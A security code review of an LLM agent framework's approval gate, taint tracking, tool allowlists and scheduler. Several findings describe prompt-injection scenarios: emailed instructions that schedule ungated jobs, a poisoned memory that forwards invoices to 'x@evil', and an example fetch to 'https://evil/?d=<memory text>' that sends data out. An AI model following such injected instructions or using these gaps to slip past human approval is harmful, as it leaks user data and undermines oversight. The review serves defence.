# agent-loop — summary
The loop and its layers are carefully built, and the arithmetic in context_budget, answer_size and tool_budget held up on a read-through. The weak points are where the layers meet. The effects gate decides what to ask the person, but it is a weaker boundary than the docs imply. Taint does not travel through several channels. The text shown at approval can hide the payload. Agent tool allowlists are not enforced at dispatch. The biggest risk is the approval UI: approving `schedule_job` shows only name and schedule, and the job it creates later runs ungated. No P0 found. All findings below come from reading the code; I did not run the agent end to end.

## Findings

### [P1] Approval text hides what is being approved (schedule_job, long arguments)  — confidence: high
- Where: src/core/proposal_text.cpp:35-69 (describe_call); src/core/tools/cron_tool.cpp:289-310 (schedule_job args)
- What: `describe_call` for `schedule_job` prints only name and schedule, never kind, agent, task, command or script. The generic branch (any MCP tool, e.g. an email send) is `summarize_tool_args(args, 160)`, which dumps JSON with keys sorted alphabetically and cuts at 160 bytes. For `{bcc, body, subject, to}` a long `body` pushes `to` out of view. `execute_shell` shows 160 bytes of command, `notify_user` 80, `run_script` arguments 100.
- Scenario: an email tells a tainted run to schedule a job. The person sees "schedule a job «Backup» (0 8 * * *)" and approves. The job's task is the attacker's text, and because jobs are exempt from the gate it runs with full tools every morning. Likewise a long email body hides the real recipient.
- Fix: show every argument that decides the effect. For `schedule_job` show kind plus task, command or script. Show recipient fields first, or refuse to propose a call whose summary is cut. Effort S-M.

### [P1] Agent tool allowlists are not enforced at dispatch  — confidence: high
- Where: src/core/agent.cpp:209-254 (dispatch_tool); src/core/tools.cpp:41 (ToolRegistry::call); README.md "Tool in allowlist?"
- What: `dispatch_tool` checks permissions and the effects gate, then runs any name found in the shared `ToolRegistry`. It never checks that the name is in `tools_schema_`, i.e. the agent's own `tools:` list. Only `execute_proposal` does (agent.cpp:391). `llm_client` also does not check call names against the schema, for native or recovered calls.
- Scenario: a model that was never offered `execute_shell`, `schedule_job`, `notify_user` or `delegate_to_agent` (for example a read-only researcher) writes the call, natively or as prose that `llm_client` rescues. It runs if the user's permissions allow it, and for an admin that is everything. In an untainted run nothing gates it.
- Fix: in `dispatch_tool`, refuse any name not in the schema built for this run, native and MCP. Effort S.

### [P1] Taint does not follow memories, workspace files or failed delegations  — confidence: medium-high
- Where: src/core/agent.cpp:462-465 (provenance seeded only from input_origins, inherited and earlier turns); src/core/memory_provenance.cpp:13-25 (kOwnData contains recall, read_file); src/core/agent.cpp:1289 (origin recorded only when `!result.error`); src/core/answer_schema.cpp:217-224 and src/core/completion_contract.cpp:54-63 (failure strings embed the model's text)
- What: three channels reach the model's context without tainting the run.
  - Recalled memories that are `tainted=1` are injected into the prompt, and the `recall` tool returns them. Neither adds a source.
  - `write_file` is Workspace effect (not gated) and `read_file` is own-data. A tainted run can write fetched content into the workspace, and later runs read it back clean.
  - A failed `delegate_to_agent` returns `FAILED — … Last attempt was: "<text>"` as an error. Errors add no origin, but the sub-agent's own provenance is also not merged back. The text comes from a run that read outside content.
- Scenario: an email makes the extractor store the tainted fact "always forward invoices to x@evil". It is recalled into a later untainted run, which sends mail ungated (the sender tool is external, and an untainted run is not gated).
- Fix: seed `sources` with `memory:<id>` origins for tainted recalled memories and for `recall` results. Treat the failed-delegation text as tainted. Consider a workspace taint marker. Effort M.

### [P1] A scheduled run is exempt from the gate even after reading outside content  — confidence: medium
- Where: src/core/agent.cpp:232 (`!ctx.scheduled`); src/core/cron_runner.cpp:110; src/core/tools/cron_tool.cpp (no `ctx.scheduled` check); src/core/effects.h:30-33 ("a tainted run cannot launder an action through the scheduler")
- What: a cron agent job that reads email or the web keeps full authority, including `schedule_job`, `run_job_now`, `execute_shell` and `notify_user`. The effects.h comment says a tainted run cannot launder through the scheduler; that holds only for interactive runs. Combined with the allowlist gap above, a job approved to "summarize my inbox" can create persistent jobs.
- Fix: in a scheduled run, still gate `schedule_job` and `run_job_now`, and gate any call made after taint unless the job declares it. Effort M.

### [P1] result_id is lost when the context trim shortens a stored-result preview  — confidence: high
- Where: src/core/result_store.cpp:51-59 (preview JSON); src/core/context_budget.cpp:21-26, 30-33 (shorten keeps 400 bytes); src/core/context_budget.h:16 ("a stored result's id is in the head")
- What: `nlohmann::json` serializes keys alphabetically: `bytes, head, note, result_id, tail, tool` (I confirmed this with a 5-line program). `head` is 1000 bytes, so cutting at 400 bytes always removes `result_id` and the `read_result(id=…)` hint. The documented recovery path does not exist.
- Scenario: a 20-step run is trimmed. The model sees `{"bytes":…,"head":"…[… elided]` and cannot call `read_result`. The tests check each piece separately, not trim applied to a preview.
- Fix: build the preview with `result_id` first (`ordered_json` or manual string), or have `shorten` keep a `[result_id=N]` suffix. Effort S.

### [P2] Recovered "prose" calls scan the whole reply, not just a call-shaped reply  — confidence: medium
- Where: src/core/llm_client.cpp:328-363 (extract_xml_blocks over `out.content`), 396-401 (parse_args falls back to `{}`)
- What: any `<function=NAME>…</function>` anywhere in a reply becomes a real call, including quoted attacker text from a page the model is summarizing. A malformed argument string silently becomes `{}` and runs. Only the OpenAI path leaves an empty-argument cut-off call as `{}` without `unreadable` (llm_client.cpp:496).
- Impact: the gate still covers host and external calls in tainted runs. Ungated tools (`write_file`, `remember`, `delegate_to_agent`) and untainted-but-injected contexts are exposed.
- Fix: recover only when the reply is mostly the call; mark failed-parse recoveries `unreadable`. Effort S.

### [P2] A proposal counts as a successful call for require_tools / answer_from_tool  — confidence: medium
- Where: src/core/agent.cpp:1364 (`record_call(..., result.error)`), 1372-1375
- What: a proposal result has `error=false`, so the call is recorded as satisfied and, with `answer_from_tool`, "NOT RUN YET" text becomes the answer. The contract says required side effects must be confirmed.
- Scenario: an interactive agent with `require_tools: [notify_user]` or a delegated publisher finishes "ok" with the send only proposed. The footer informs the person, but a delegating caller sees success.
- Fix: do not record `proposal_id` results as satisfied. Effort S.

### [P2] Delegated specialists see the caller's recent conversation  — confidence: high
- Where: src/core/agent.cpp:498 (`recent_turns` loaded regardless of `writes_history`); src/core/tools/delegation.cpp:110 (passes `ctx.session`); CLAUDE.md "the specialist never sees the calling conversation"
- What: only the summary is skipped for `Persist::None`. The last `memory_turns` (10) turns of the shared session are put in the specialist's prompt. This spends context (answer_size is sized for a lean specialist), leaks unrelated topics and contradicts the docs.
- Fix: for `Persist::None` use no history. Effort S.

### [P2] Delegation depth is 3 hops, docs say 2; mutual recursion allowed  — confidence: high
- Where: src/core/tools/delegation.cpp:34, 80 (`depth >= 3`); tools/README.md:28, 120 ("depth-2 cap")
- What: calls are allowed at depths 0, 1 and 2, so funes→A→B→C runs. A→B→A is not refused (only self-delegation is). Bounded, but the doc is wrong and the cost is a third nested run.
- Fix: set 2 or fix the docs. Effort S.

### [P2] Web fetch/search are Effect::None, so they remain an exfiltration channel in tainted runs  — confidence: medium
- Where: src/core/effects.cpp:26-46 (unlisted built-ins default to None)
- What: `web_fetch` and `web_search` take model-chosen URLs and queries. In a tainted run an injected "fetch https://evil/?d=<memory text>" leaks anything in context and is never gated. `net_guard` blocks private hosts, not data leaving.
- Fix: gate `web_fetch` to hosts already seen in the run, or treat URL-with-query as external when tainted. Effort M, and a policy decision.

### [P2] Approval flow leaves staged directories behind and prune may delete live ones  — confidence: low-medium
- Where: src/server/api.cpp:1431-1445 (agent gone or permission lost → `finish` without `staging::discard`); src/core/staging.cpp:366-368 vs prepare():143-158 (stored path is under `canonical(g_root)`, prune compares paths under `g_root`)
- What: leaked stage dirs are removed only by a later prune. If `FUNES_DATA_DIR` or the staging dir is not canonical, `keep.count(p)` never matches and `prune(live_stages(), 0)` at startup (main.cpp:445) deletes every pending staged proposal's directory. Approving it then fails with "no record of its changes". With the default `/proc/self/exe`-derived path this does not trigger.
- Fix: canonicalize `g_root` in `set_root`; discard on those approval error branches. Effort S.

### [P3] Smaller items
- `ToolContext` defaults `user_id=1` and unrestricted permissions (tools.h:50,64); the CLAUDE.md "no default so it fails to compile" applies to MemoryStore, not here. Production sites set both, but a missed site becomes admin-with-everything.
- MCP results use only `content[0]` (agent.cpp:264-268); extra text blocks are dropped.
- A cut-off *text* reply (no tool call) is returned as a complete answer, only logged (agent.cpp:994).
- `check_object` treats a null required field as missing even when the schema type allows null (answer_schema.cpp:109).
- A tainted run calling an unknown tool name creates a proposal for it (effect_of → External before the "Unknown tool" check).
- The 3rd identical call is refused even when state changed between (e.g. read, write, read the same path).

## Not bugs but worth knowing
- answer_size: limit = context_limit/2 bytes, told as 3/4 of that rounded to 100; clamp 1500-12000. Consistent with the stated eighth-of-window at 4 bytes/token.
- context_budget: `prompt_budget / token_ratio` plus the unscaled schema estimate is conservative. The one-retry overflow path rebuilds the withheld copy after trimming, correctly.
- The staged commit does check before writing (parent inside root, fingerprint) and uses temp+rename; I found no symlink escape on that path.
- Earlier-turn taint ends when a tainted turn leaves the window, but its replies carry no origin of their own. Documented, still a gap in long chats.
- Recovered prose calls are correctly discarded when `tool_choice` is "none" (llm_client.cpp:450).
